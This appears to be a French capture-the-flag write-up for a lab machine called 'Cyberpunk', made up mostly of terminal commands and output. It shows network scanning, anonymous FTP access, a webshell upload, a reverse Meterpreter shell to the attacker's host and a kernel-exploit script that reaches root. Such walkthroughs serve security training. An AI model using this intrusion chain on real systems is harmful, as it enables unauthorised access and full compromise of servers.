# Cyberpunk

## 🖥️ **rNET**

Découverte d’hotes

```
┌──[m0rph3u5@parrot]─[~/Scripts]
└──╼ $sudo ./rNET.sh 
                                               
░       ░░░   ░░░  ░░        ░░        ░
▒  ▒▒▒▒  ▒▒    ▒▒  ▒▒  ▒▒▒▒▒▒▒▒▒▒▒  ▒▒▒▒
▓       ▓▓▓  ▓  ▓  ▓▓      ▓▓▓▓▓▓▓  ▓▓▓▓
█  ███  ███  ██    ██  ███████████  ████
█  ████  ██  ███   ██        █████  ████
                                                   
                                                
by M0rPH3U53

🔍 Scan ARP...100%
 
[+] Hotes 
 
┌────────────────┬───────────────────┬──────────────────────────────┐
│       🖥️       │         ⚙️        │              🏭              │
├────────────────┼───────────────────┼──────────────────────────────┤
│ 192.168.56.1   │ 0a:00:27:00:00:00 │ Unknown vendor               │
│ 192.168.56.2   │ 08:00:27:06:49:51 │ PCS Systemtechnik GmbH       │
│ 192.168.56.254 │ 08:00:27:05:87:b3 │ PCS Systemtechnik GmbH       │
└────────────────┴───────────────────┴──────────────────────────────┘
 
[+] Total: 3
```

&nbsp;

## <span style="color: #dddddd;">👁️</span> **Massap**

```shell
┌─[m0rph3u5@parrot]─[~/Documents]
└──╼ $sudo ./massap.sh

   *                                
 (  `                               
 )\))(      )             )         
((_)()\  ( /(  (   (   ( /(  `  )   
(_()((_) )(_)) )\  )\  )(_)) /(/(   
|  \/  |((_)_ ((_)((_)((_)_ ((_)_\  
| |\/| |/ _` |(_-<(_-</ _` || '_ \) 
|_|  |_|\__,_|/__//__/\__,_|| .__/  
                            |_|     
by M0rPH3U53

      
[i] IP: 192.168.56.254
[i] Rate: 1000
 
🔥 Masscan 192.168.56.254...100%
👁️  Nmap 192.168.56.254...100%
 
[+] 21/tcp open
[+] 22/tcp open
[+] 80/tcp open
 
📋 Rapport --> /home/m0rph3u5/Massap
```

&nbsp;

## **<span style="color: #dddddd;">🖥️</span> NetExec**

Fichier disponible sur le `FTP`

```
┌─[m0rph3u5@parrot]─[~]
└──╼ $nxc ftp 192.168.56.254 -u '' -p '' --ls
FTP           192.168.56.254  21     192.168.56.254   [+] : - Anonymous Login!
FTP           192.168.56.254  21     192.168.56.254   [*] Directory Listing
FTP           192.168.56.254  21     192.168.56.254   drwxrwxrwx   3 0        0            4096 May  1  2024 .
FTP           192.168.56.254  21     192.168.56.254   drwxrwxrwx   3 0        0            4096 May  1  2024 ..
FTP           192.168.56.254  21     192.168.56.254   drwxr-xr-x   2 0        0            4096 May  1  2024 images
FTP           192.168.56.254  21     192.168.56.254   -rw-r--r--   1 0        0             713 May  1  2024 index.html
FTP           192.168.56.254  21     192.168.56.254   -rw-r--r--   1 0        0             923 May  1  2024 secret.txt
```

&nbsp;

Upload d’une webshell

```
┌─[m0rph3u5@parrot]─[~/Desktop/webshell]
└──╼ $nxc ftp 192.168.56.254 -u '' -p '' --put webshell.php webshell.php
FTP           192.168.56.254  21     192.168.56.254   [+] : - Anonymous Login!
FTP           192.168.56.254  21     192.168.56.254   [+] Uploaded: webshell.php to webshell.php
┌─[m0rph3u5@parrot]─[~/Desktop/webshell]
└──╼ $nxc ftp 192.168.56.254 -u '' -p '' --ls
FTP           192.168.56.254  21     192.168.56.254   [+] : - Anonymous Login!
FTP           192.168.56.254  21     192.168.56.254   [*] Directory Listing
FTP           192.168.56.254  21     192.168.56.254   drwxrwxrwx   3 0        0            4096 Dec 17 16:06 .
FTP           192.168.56.254  21     192.168.56.254   drwxrwxrwx   3 0        0            4096 Dec 17 16:06 ..
FTP           192.168.56.254  21     192.168.56.254   drwxr-xr-x   2 0        0            4096 May  1  2024 images
FTP           192.168.56.254  21     192.168.56.254   -rw-r--r--   1 0        0             713 May  1  2024 index.html
FTP           192.168.56.254  21     192.168.56.254   -rw-r--r--   1 0        0             923 May  1  2024 secret.txt
FTP           192.168.56.254  21     192.168.56.254   -rw-r--r--   1 ftp      nogroup      1116 Dec 17 16:06 webshell.php
```

&nbsp;

## **<span style="color: #dddddd;">💥</span> Metasploit - webshell**

Exécution de la webshell

```
[msf](Jobs:0 Agents:0) exploit(multi/handler) >> run
[*] Started reverse TCP handler on 192.168.56.149:4444 
[*] Sending stage (72676 bytes) to 192.168.56.254
[*] Meterpreter session 1 opened (192.168.56.149:4444 -> 192.168.56.254:36240) at 2026-12-17 16:09:44 +0000

(Meterpreter 1)(/var/www/html) > getuid
Server username: www-data
```

&nbsp;

## **🛰️ fullEx**

Élévation de privilège

```
www-data@Cyberpunk:/tmp/fullEx$ ./fullEx.sh -LinPeas

╔══════════╣ Checking for Copy Fail (CVE-2026-31431) (T1068)
╚ https://copy.fail/
╚ https://www.cve.org/CVERecord?id=CVE-2026-31431
VULNERABLE: non-destructive AF_ALG/splice page-cache write triggered

╔══════════╣ Kernel Exploit Registry (T1068)
═╣ Operating system ............. Linux
═╣ Kernel release ............... 6.1.0-20-amd64
═╣ Comparable version ........... 6.1.0.20
═╣ Data chunk limit ............. max 25 rows per KERNEL_CVE_DATA_* variable (1..22)
═╣ Kernel config source ......... /boot/config-6.1.0-20-amd64
CVE: CVE-2023-0386 | Name: OverlayFS suid smuggle | Match data: pkg=linux-kernel,ver>=5.11,ver<=6.2,CONFIG_USER_NS=y,sysctl:kernel.unprivileged_userns_clone==1 | Tags: ubuntu=22.04.1{kernel:5.15.0-57-generic} | Rank: 1 | Details: CONFIG_USER_NS needs to be enabled && kernel.unprivileged_userns_clone=1 required
CVE: CVE-2025-38236 | Name: AF_UNIX MSG_OOB UAF | Match data: pkg=linux-kernel,ver>=5.15,ver<6.1.143 | Tags: 1 | Rank: Fixed in stable 6.1.143
CVE: CVE-2026-43503 | Name: DirtyClone | Match data: pkg=linux-kernel,ver>=5.16,ver<6.1.174 | Tags: 1 | Rank: Fixed in stable 6.1.174; exploit path is in the networking stack and may be mitigated by removing the relevant ESP modules
CVE: CVE-2026-46331 | Name: pedit COW | Match data: pkg=linux-kernel,ver>=5.18,ver<6.12.94 | Tags: 1 | Rank: Fixed in stable 6.12.94; exploit path uses the traffic-control act_pedit subsystem
CVE: CVE-2026-46333 | Name: ptrace exit-race | Match data: pkg=linux-kernel,ver>=5.16,ver<6.1.173,cmd:[ "$(cat /proc/sys/kernel/yama/ptrace_scope 2>/dev/null || echo 0)" -lt 2 ] | Tags: 1 | Rank: Upstream issue introduced in 4.10; fixed in 6.1.173; mitigated by kernel.yama.ptrace_scope >= 2
═╣ Kernel vulns found: 5

╔══════════╣ Checking for Dirty Frag (CVE-2026-43284 / CVE-2026-43500) (T1068)
╚ https://ubuntu.com/blog/dirty-frag-linux-vulnerability-fixes-available
╚ https://www.cve.org/CVERecord?id=CVE-2026-43284
╚ https://www.cve.org/CVERecord?id=CVE-2026-43500
CVE-2026-43284 (xfrm-ESP): autoloadable: esp4 esp6 xfrm_user ipcomp6
CVE-2026-43500 (rxrpc): autoloadable: rxrpc
modprobe mitigation (xfrm-ESP): not found
modprobe mitigation (rxrpc): not found
Unprivileged user namespaces: enabled
Kernel build predates upstream fix (2026-05-08): likely unpatched unless distro backport.
LIKELY VULNERABLE to CVE-2026-43284 (xfrm-ESP).
LIKELY VULNERABLE to CVE-2026-43500 (rxrpc).
Mitigation: 'install esp4/esp6/rxrpc /bin/false' in /etc/modprobe.d/, then rmmod;
or sysctl kernel.unprivileged_userns_clone=0; or apply distro patches.

```

&nbsp;

💀 **PeditCow**

```
www-data@Cyberpunk:/tmp/fullEx$ ./fullEx.sh -PeditCow
./fullEx.sh -PeditCow
root@Cyberpunk:/tmp/fullEx# 
```

&nbsp;
